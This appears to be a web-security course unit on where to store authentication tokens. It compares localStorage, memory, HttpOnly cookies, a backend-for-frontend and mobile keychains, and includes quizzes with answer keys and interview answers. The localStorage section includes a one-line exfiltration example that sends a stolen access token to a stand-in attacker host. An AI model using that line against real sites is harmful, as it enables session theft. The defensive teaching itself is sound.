title: Where to Keep Tokens

Between two requests, a token has to sit somewhere: in browser storage, in a JavaScript variable, in a cookie, on a server, or in a phone's secure enclave. Each place trades one attack for another, and the right answer depends on what kind of app you are building.

## Cheat sheet

| Place | Readable by page scripts | Sent automatically | Survives reload | Main risk |
| --- | --- | --- | --- | --- |
| `localStorage` | Yes | No | Yes, forever | XSS steals it |
| `sessionStorage` | Yes | No | Yes, same tab only | XSS steals it |
| Memory (a JS variable) | Harder | No | No | XSS can still intercept; lost on reload |
| HttpOnly cookie | No | Yes, to its site | Yes | CSRF, handled by SameSite and CSRF tokens |
| Backend for frontend (BFF) | No: tokens stay on the server | The BFF session cookie is | Yes | CSRF on the BFF; the BFF is one more service |
| iOS Keychain, Android Keystore | Only your app | No | Yes | A rooted or jailbroken device |
| Secret manager (servers) | Only granted services | No | Yes | Leaks through logs, repos and env dumps |

> remember Words first: **XSS** (cross-site scripting) is an attacker's script running inside your page, with all the powers your own code has ([XSS](#s03)). **CSRF** (cross-site request forgery) is another site making the user's browser send a request to yours, cookies included ([CSRF](#s04)). An **origin** is scheme + host + port, like `https://app.shop.example`; storage is kept per origin. **Same-site** means the same registrable domain (`app.shop.example` and `api.shop.example` are same-site). A **SPA** (single-page app) is a site whose page is built by JavaScript that calls APIs. See [browser storage](#f10) and [cookies](#f08) for the basics.

## The question every client must answer

After login, the client holds an access token (and often a refresh token, see [refresh tokens](#u07)). It must keep it somewhere until the next request, and every option answers three questions differently:

1. **Can a script on the page read it?** If yes, an XSS bug can send it to the attacker, who can then use it from anywhere until it expires.
2. **Does the browser send it by itself?** If yes, another site can make the browser send it (CSRF), so you need SameSite and CSRF defences.
3. **Does it survive a reload, and is it shared by tabs?** That decides whether the user stays logged in and how much code you need.

No place says "no, no, yes" to everything without help. That is why this is a favourite interview question: the answer is a trade-off, not a fact.

## localStorage and sessionStorage

The simplest thing works, and is the most common choice in tutorials:

```js the tutorial way
const { access_token } = await (await fetch("/auth/login", { method: "POST", body: form })).json();
localStorage.setItem("access_token", access_token);

// later
fetch("/api/orders", { headers: { Authorization: `Bearer ${localStorage.getItem("access_token")}` } });
```

`localStorage` belongs to the **origin**, not to your code. Any script that runs in the page can read it: your code, every npm package you bundled, the analytics and chat widgets you included, and any script an attacker manages to inject. One XSS bug, and this line sends the token away:

```js what an injected script does
new Image().src = "https://evil.example/c?t=" + encodeURIComponent(localStorage.getItem("access_token"));
```

From then on the attacker uses the token from their own machine, with no page open, until it expires. If the refresh token is in `localStorage` too, that can be weeks.

`sessionStorage` is the same with a shorter life: one tab, cleared when the tab closes. It is exactly as readable by injected script.

> trap Not a fix: "we encrypt the token before putting it in localStorage" does not help. The code that decrypts it runs in the same page, so the injected script can call it too.

### A token is kept in `sessionStorage` instead of `localStorage` "for security". What does that change against XSS?
level: easy
options: XSS can no longer read it | sessionStorage is sent as a cookie | The browser encrypts sessionStorage | Nothing important: injected script reads sessionStorage just as easily; it only disappears sooner when the tab closes
answer: d
sim: u08-steal store=sessionStorage
1. Both storages are plain key-value stores readable by any script of the same origin.
2. `sessionStorage.getItem("access_token")` works for the attacker exactly as `localStorage.getItem` does.
3. The only difference is lifetime and scope: one tab, cleared on close. That limits leftovers on shared computers, not XSS.

## A token in memory

Keeping the access token in a JavaScript variable, inside a closure rather than on `window`, removes it from every storage API an attacker can list:

```js auth.js: the token never touches storage
let accessToken = null;
export const setToken = (t) => { accessToken = t; };
export const authHeader = () => (accessToken ? { Authorization: `Bearer ${accessToken}` } : {});
```

It is harder to steal, not impossible: injected script can replace `window.fetch` with its own version and read every header your code sends, or wait for the next refresh response. It also has a cost: **a reload wipes it**. So memory storage is always paired with a way to get a fresh access token at start-up, usually a refresh token in an HttpOnly cookie:

```sim flow
title=a SPA keeps its access token in memory
parties=Browser|Auth API|API
steps=Browser: page loads, no token yet :: Memory is empty after every reload or new tab.|Browser>Auth API: POST /auth/refresh :: The refresh token rides in an HttpOnly, SameSite=Strict cookie that scripts cannot read.|Auth API: check and rotate the refresh token :: Used once, replaced, family checked.|Auth API>>Browser: access_token (15 min) + new cookie :: The access token goes into a variable, never into storage.|Browser>API: GET /orders + Bearer :: The app adds the header from memory.|API>>Browser: 200 the orders :: Before exp, the app refreshes again the same way.
```

### A SPA keeps its access token only in a JavaScript variable. What happens when the user presses reload?
level: easy
options: The token is kept by the browser | The token moves to localStorage | The variable is gone, so the app must get a new access token, for example from a refresh token in an HttpOnly cookie, or ask the user to log in | The page cannot reload
answer: c
sim: u08-steal store=memory
1. A reload throws away the whole JavaScript world of the page, variables included.
2. To avoid a login on every reload, the app calls a refresh endpoint at start-up; the refresh token comes along in a cookie scripts cannot read.
3. This is the usual pairing: access token in memory, refresh token in an HttpOnly cookie.

### An app keeps its token in a closure variable instead of localStorage. An attacker has found an XSS bug. Which is still possible?
level: medium
options: Nothing, the token is unreachable | The injected script can wrap `window.fetch` to read the Authorization header as the app sends it, or simply make API calls through the app's own code | Only reading cookies | Only reading localStorage
answer: b
sim: u08-steal store=memory
1. A closure hides the token from storage APIs, so `localStorage.getItem` finds nothing.
2. But the attacker's script runs in the same page as the app's code: it can replace `fetch` before the app calls it and copy every header that passes through.
3. Memory storage raises the bar; it does not make XSS harmless. Short token lifetimes and preventing XSS remain essential.

## HttpOnly cookies, and the CSRF they bring back

Put the token in a cookie marked `HttpOnly`, and no script, yours or an attacker's, can read it:

```http the server sets the token as a cookie
HTTP/1.1 200 OK
Set-Cookie: __Host-at=eyJhbGciOiJFUzI1NiJ9...; Path=/; HttpOnly; Secure; SameSite=Strict; Max-Age=900
```

```js the browser sends it by itself
fetch("/api/orders", { credentials: "include" });   // same-origin requests send cookies anyway
```

That fixes theft and creates the opposite problem: the browser now attaches the cookie **by itself**, so another site might make it send a request the user never meant to. That is CSRF, and the defences are well known:

- `SameSite=Strict` or `Lax` on the cookie: the browser leaves it off requests that start on other sites (Lax still sends it on top-level link clicks, so GET requests must never change anything).
- Check the `Origin` header on every state-changing request.
- A **CSRF token** for anything that needs `SameSite=None`.

```js reject state-changing requests from other origins
const ALLOWED = new Set(["https://app.shop.example"]);
app.use((req, res, next) => {
  if (["GET", "HEAD", "OPTIONS"].includes(req.method)) return next();
  if (!ALLOWED.has(req.get("origin"))) return res.status(403).json({ error: "bad origin" });
  next();
});
```

Cookies work smoothly when the SPA and the API are **same-site**: `app.shop.example` calling `api.shop.example`, or one origin with the API under `/api`. If they are on different sites (`shop-app.com` calling `shop-api.net`), the cookie becomes a third-party cookie, which Safari and Firefox block by default and Chrome lets users block. Put the API on a subdomain of the app's domain, or put a BFF in front of it.

> trap XSS still wins while the page is open: HttpOnly stops the token from being **taken away**, but injected script can still call your API from inside the page, and the browser adds the cookie. No storage choice survives XSS; storage only decides whether the damage ends when the tab closes. Preventing XSS (output encoding, a strict Content Security Policy) is the real defence.

### A SPA at `app.shop.example` stores its token in an HttpOnly cookie for `api.shop.example`. A malicious page on `evil.example` submits a hidden form to `api.shop.example/transfer`. With `SameSite=Lax`, is the cookie sent?
level: medium
options: Yes, cookies are always sent | Only if the user is on the SPA at the same time | No: a cross-site POST from evil.example does not carry a Lax cookie | Only over HTTP
answer: c
sim: u08-steal store=cookie samesite=Lax
1. The form starts on `evil.example`, a different site from `shop.example`, so the request is cross-site.
2. `SameSite=Lax` cookies are sent cross-site only on top-level navigations with safe methods (GET links). A POST form is not one.
3. So the request arrives without the cookie and is refused. With `SameSite=None` it would arrive logged in, and you would need a CSRF token.

### A SPA on `shop-app.com` calls its API on `shop-api.net` with an HttpOnly session cookie. It works in Chrome, but Safari users are never logged in. Why?
level: medium
options: The API is on a different site, so its cookie is a third-party cookie in the app's requests, and Safari blocks those | Safari does not support HttpOnly | The cookie needs to be in localStorage | Safari needs SameSite=Strict
answer: a
1. `shop-app.com` and `shop-api.net` are different registrable domains, so requests from the app to the API are cross-site.
2. A cookie sent on a cross-site request is a third-party cookie, whatever `SameSite=None` says: Safari blocks it by default, and Firefox keeps it in a separate jar per site (Total Cookie Protection), so the cookie set when the user visited the API's own site is not the one sent.
3. Serve the API from a subdomain of the app's site (`api.shop-app.com`), or put a BFF on the app's own origin.

### Which pair of attacks is the core of the "localStorage versus HttpOnly cookie" trade-off?
level: easy
options: SQL injection and XSS | Replay and timing attacks | Phishing and brute force | XSS stealing a token from storage, versus CSRF riding on a cookie the browser sends by itself
answer: d
sim: u08-steal store=localStorage
1. Storage scripts can read exposes the token to XSS theft, but nothing is sent automatically, so CSRF is not a concern.
2. An HttpOnly cookie hides the token from scripts, but the browser sends it by itself, so CSRF must be handled.
3. CSRF has cheap, reliable defences today (SameSite, Origin checks, tokens). Token theft by XSS has none except preventing XSS, which is why HttpOnly cookies are usually preferred for browser apps.

## The trade-off, all in one place

Pick a place for the token, then tap each row: the attacker has XSS on your page, or controls another site the user visits.

```sim u08-steal
store=localStorage
samesite=Lax
```

| | localStorage | sessionStorage | Memory | HttpOnly cookie | BFF |
| --- | --- | --- | --- | --- | --- |
| XSS can take the token away | Yes | Yes | Harder | No | No, it is not in the browser |
| XSS can act as the user on the page | Yes | Yes | Yes | Yes | Yes |
| CSRF possible | No | No | No | Only without SameSite or Origin checks | Same as cookie |
| Survives reload | Yes | Same tab | No | Yes | Yes |
| Work for the frontend | Least | Least | Refresh logic | Little | Least, but you run a backend |

The modern recommendation for browser apps, in order of preference:

1. **BFF**: tokens stay on a server you control; the browser gets an HttpOnly session cookie.
2. **Same-site HttpOnly cookies** set by your own auth API, with SameSite and Origin checks.
3. **Access token in memory**, refresh token in an HttpOnly cookie, both short-lived and rotated.
4. `localStorage` only for low-value tokens, with very short lifetimes and a strong Content Security Policy.

### A security review says: "Access tokens in localStorage, valid for 7 days, refresh tokens there too." Which single change reduces the damage of an XSS bug the most?
level: medium
options: Rename the keys in localStorage | Move tokens out of reach of scripts (HttpOnly cookie or BFF) and shorten access tokens to minutes | Base64-encode the tokens | Use sessionStorage instead
answer: b
1. Renaming or encoding changes nothing: the attacker's script runs your own code paths or simply lists the storage.
2. sessionStorage is equally readable.
3. Taking tokens out of script reach means XSS can no longer carry them away; short lifetimes cap what a stolen access token is worth.

## Backend for frontend (BFF)

The strongest pattern for browser apps: **do not give the browser any tokens at all**. A small server-side component, the backend for frontend, does the OAuth login, keeps the access and refresh tokens in its own session store, and proxies API calls, adding the token on the way. The browser only holds an ordinary HttpOnly session cookie for the BFF ([sessions](#u04)).

```sim flow
title=a backend for frontend holds the tokens
parties=Browser|BFF|Auth server|API
steps=Browser>BFF: GET /login :: The BFF starts the OAuth authorization code flow with PKCE.|BFF>Auth server: code exchange (server side) :: The BFF is a confidential client: it has its own client secret.|Auth server>>BFF: access + refresh token :: Kept in the BFF's session store, never sent to the browser.|BFF>>Browser: Set-Cookie: __Host-sid (HttpOnly) :: An ordinary session cookie, SameSite=Strict.|Browser>BFF: GET /api/orders + cookie :: The SPA calls its own origin; no token in sight.|BFF>API: GET /orders + Bearer token :: The BFF adds the access token, refreshing it first if needed.|API>>BFF: 200 orders :: The API sees a normal bearer token.|BFF>>Browser: 200 orders :: XSS in the page can still call /api while the page is open, but there is no token to steal.
```

```js bff.js: the proxy part
app.use("/api", requireSession, express.json(), async (req, res) => {
  const token = await freshAccessToken(req.session);          // refreshes on the server when close to exp
  const upstream = await fetch(`https://api.shop.example${req.url}`, {
    method: req.method,
    headers: { Authorization: `Bearer ${token}`, "Content-Type": "application/json" },
    body: ["GET", "HEAD"].includes(req.method) ? undefined : JSON.stringify(req.body),
  });
  res.status(upstream.status).type(upstream.headers.get("content-type") ?? "application/json");
  res.send(Buffer.from(await upstream.arrayBuffer()));
});
```

What the BFF buys and costs:

- Tokens never reach the browser, so XSS cannot exfiltrate them; refresh tokens can be long-lived and rotated safely on the server.
- The BFF is a **confidential client** with its own secret, which the OAuth server can trust more than a public SPA.
- It is one more service to run, and every API call takes one extra hop. CSRF protection now applies to the BFF's cookie.

The IETF's guidance for browser-based OAuth apps describes the BFF as the most secure option, followed by a token-mediating backend, then a pure browser client.

### What does a BFF protect against that an HttpOnly-cookie SPA calling the API directly does not?
level: hard
options: Nothing, they are the same | XSS running in the page | CSRF, which a BFF makes impossible | With a BFF, OAuth tokens (including the refresh token) are never in the browser at all, and the OAuth client can be confidential with its own secret
answer: d
1. Both keep tokens away from page scripts, and in both, XSS can still make requests while the page is open.
2. The BFF goes further: the access and refresh tokens exist only on the server, and the client that talks to the auth server holds a secret, so stolen browser state is just a session cookie the server can kill.
3. CSRF still has to be handled for the BFF's cookie, with SameSite and Origin checks.

## Silent refresh

**Silent refresh** means getting a new access token without the user noticing. There have been two ways:

- **The old way**: a hidden iframe loads the auth server's `/authorize` page with `prompt=none`, relying on the auth server's own session cookie. Now that browsers block or partition third-party cookies (Safari blocks them, Firefox gives each site its own jar), the auth server's real session cookie is not sent inside an iframe on another site, and the trick fails unless the auth server is same-site with the app.
- **The current way**: a refresh token, rotated on every use, kept in an HttpOnly cookie for your own auth endpoint (or held by a BFF). Refresh a minute before `exp`, and once at start-up.

> tip Tabs: several tabs refreshing at once with a rotating refresh token look like reuse. Let one tab refresh and share the result (`BroadcastChannel`, or the Web Locks API), or let the BFF do it on the server.

### A SPA's silent refresh with a hidden iframe to `login.idp-example.com` stopped working in Safari. Why?
level: medium
options: Safari blocks iframes | The access token was too long | Safari blocks third-party cookies, so the identity provider's session cookie is not sent inside the iframe and prompt=none returns login_required | PKCE was missing
answer: c
1. The iframe is on the identity provider's domain inside the app's page, so its cookies are third-party cookies there.
2. Safari's tracking prevention does not send them, so the identity provider sees no session and answers `login_required`.
3. Use refresh token rotation (or a BFF) instead, or put the login domain on the same site as the app (`login.shop.example`).

## Mobile apps, servers and URLs

**Mobile apps** have no XSS in the browser sense and no cookies by default, but the phone can be lost, backed up or rooted:

- Store tokens in the **iOS Keychain** (with an accessibility class such as "when unlocked, this device only") or protected by the **Android Keystore** (a hardware-backed key that encrypts the stored token). Libraries like `react-native-keychain` and `flutter_secure_storage` wrap both.
- Never in plain `UserDefaults`, `SharedPreferences`, `AsyncStorage` or files: they end up in backups and are readable on rooted devices.
- Log in through the **system browser** (`ASWebAuthenticationSession`, Android Custom Tabs) with the authorization code flow and PKCE (RFC 8252), never an embedded web view that could read the password ([OAuth](#u09)).
- Never ship a client secret or long-lived API key in the app: anything in the bundle can be extracted.

**Servers and scripts** calling other APIs:

- Keep tokens and keys in a **secret manager** (AWS Secrets Manager, GCP Secret Manager, Vault) or in environment variables injected at deploy time; never in the repository.
- Prefer short-lived tokens obtained at run time (OAuth client credentials, cloud workload identity) over long-lived keys.
- Scrub `Authorization` headers from logs and error reports.

```bash a secret fetched at start-up, never committed
export PAYMENTS_TOKEN="$(aws secretsmanager get-secret-value --secret-id prod/payments-token --query SecretString --output text)"
```

**Never in URLs.** A token in a query string (`?access_token=...`) or a path is copied into server logs, proxy logs, browser history, bookmarks, analytics and the `Referer` header. The one place OAuth used to put tokens in URLs, the implicit flow's `#access_token=` fragment, is exactly why the implicit flow is deprecated in favour of the authorization code flow with PKCE.

### A mobile app stores its refresh token in plain SharedPreferences. What is the main risk?
level: medium
options: The file is readable on rooted devices and may be copied into backups, so the token can be taken off the phone and used elsewhere | SharedPreferences are slow | Android deletes it daily | Tokens there cannot be refreshed
answer: a
1. SharedPreferences is an ordinary XML file in the app's folder; root access, some backups and debugging tools can read it.
2. A refresh token is a weeks-long login, so a copy lets someone act as the user from another device.
3. Encrypt it with a key held in the Android Keystore (on iOS, use the Keychain), and keep rotation with reuse detection on the server.

### A developer adds the payments API token to `config.js` in a public repository "just for the demo". It is removed one commit later. Is the problem solved?
level: easy
options: Yes, it is gone from the code | No: it is still in the git history and may already have been scraped; revoke it and issue a new one | Yes, if the repo is made private | Only if the token was a JWT
answer: b
1. Git keeps every old version, so anyone can read the token from the earlier commit.
2. Bots scan public repositories for secrets within minutes of a push.
3. The only fix is to revoke the token at its provider and create a new one, kept in a secret manager or environment variable from now on.
trap: Rewriting history does not un-leak a secret. Revoke first.

## Interview questions

### Where should a web app store its access token: localStorage or a cookie? *
level: medium
It is a trade-off between **XSS** and **CSRF**:

| | localStorage | HttpOnly cookie |
| --- | --- | --- |
| XSS can steal it | Yes, with one line | No |
| CSRF | Not possible (header added by code) | Possible; stopped by SameSite, Origin checks, CSRF tokens |
| Works across sites | Yes | Needs same-site or a BFF |

My answer: prefer **HttpOnly, Secure, SameSite cookies** (or a BFF), because CSRF has reliable, cheap defences while token theft through XSS has none except preventing XSS entirely, and every third-party script on the page can read localStorage. Add: XSS can still act as the user while the page is open whatever you choose, so a Content Security Policy and output encoding are still essential; and keep access tokens short either way.

### What is the Backend for Frontend pattern and why is it recommended? *
level: medium
A **BFF** is a small server that belongs to the frontend. It:

1. runs the OAuth login (authorization code + PKCE) as a **confidential client** with its own secret;
2. keeps the access and refresh tokens in its server-side session;
3. gives the browser only an HttpOnly, Secure, SameSite session cookie;
4. proxies API calls, adding the access token and refreshing it when needed.

Why: tokens never reach the browser, so XSS cannot exfiltrate them; refresh tokens can be rotated safely on the server; the auth server deals with a confidential client. Costs: another service, an extra hop, and CSRF protection on the BFF's cookie. The IETF's browser-app guidance ranks it as the most secure architecture.

### Explain the XSS versus CSRF trade-off in token storage. *
level: medium
- Storage that scripts can read (localStorage, sessionStorage, variables) is **not sent automatically**, so CSRF cannot use it, but **XSS can read and steal it**.
- Cookies marked HttpOnly **cannot be read** by scripts, so XSS cannot steal them, but the browser **sends them automatically**, so CSRF can ride on them.

```sim u08-steal
store=cookie
samesite=Lax
```

Then the key insight: CSRF is largely solved by `SameSite=Lax/Strict`, `Origin` checks and CSRF tokens; XSS theft has no equivalent switch. And neither choice survives XSS fully: injected script can always make requests from the page. HttpOnly only stops it from **taking the credential away** for later use.

### How do you keep a SPA logged in across reloads without localStorage?
level: medium
- Keep the **access token in memory** (a module variable), short-lived.
- Keep a **refresh token in an HttpOnly, Secure, SameSite=Strict cookie** scoped to the refresh path, set by your own auth API on the same site.
- On start-up and a little before each expiry, call `POST /auth/refresh`; the cookie comes along, the server rotates it and returns a new access token.
- Coordinate tabs so only one refreshes at a time.

Or use a BFF, where the browser only has a session cookie. Old-style silent refresh with a hidden iframe and `prompt=none` breaks when third-party cookies are blocked.

### How should a mobile app store tokens and log users in?
level: medium
- Tokens in the **Keychain** (iOS) or encrypted with a **Keystore** key (Android); never plain preferences, files or logs.
- Login with the **system browser** (ASWebAuthenticationSession, Custom Tabs), authorization code + **PKCE** (RFC 8252); no embedded web views, which could capture passwords.
- The app is a **public client**: no client secret in the bundle; anything shipped can be extracted.
- Short access tokens; refresh tokens rotated with reuse detection, or sender-constrained with DPoP.
- Optionally gate refresh-token use behind biometrics for sensitive apps.

### How should a backend service store the credentials it uses to call other APIs?
level: easy
- In a **secret manager** (Vault, AWS Secrets Manager, GCP Secret Manager) or injected as environment variables at deploy time; never in source code, images or the repository.
- Prefer **short-lived credentials** fetched at run time: OAuth client credentials, cloud workload identity, mTLS certificates that rotate automatically.
- Give each service its **own** credential with the least scope, so one leak is contained and revocable.
- Keep them out of logs, crash reports and `env` dumps; rotate them on a schedule and immediately after any leak.

### Why must tokens never be put in URLs?
level: easy
Because URLs are copied everywhere:

- server, proxy and load-balancer **access logs**;
- **browser history**, bookmarks, and shared links;
- the **Referer** header sent to other sites when the user clicks out, and to third-party scripts and images on the page;
- **analytics** and monitoring tools that record page URLs.

A bearer token works for anyone who holds it, so each copy is a working login. This is one reason the OAuth implicit flow (`#access_token=` in the redirect) is deprecated in favour of the authorization code flow with PKCE, where only a short-lived, single-use code appears in the URL.

### If an attacker gets XSS on your page, does storing tokens in HttpOnly cookies make you safe?
level: hard
No. It limits the damage, but does not prevent it:

- The attacker's script runs **as your page**. It can call your API with `fetch`, and the browser attaches the HttpOnly cookie. It can read any data the page can see and perform any action the user can.
- What HttpOnly removes is **exfiltration**: the attacker cannot copy the credential and keep using it after the tab closes, from another machine, for days.

So the defence is layered: prevent XSS (framework auto-escaping, no `innerHTML` with user data, a strict Content Security Policy with nonces, Trusted Types), keep credentials out of script reach, keep tokens short-lived, require re-authentication (password or passkey) for sensitive actions, and monitor for unusual activity.
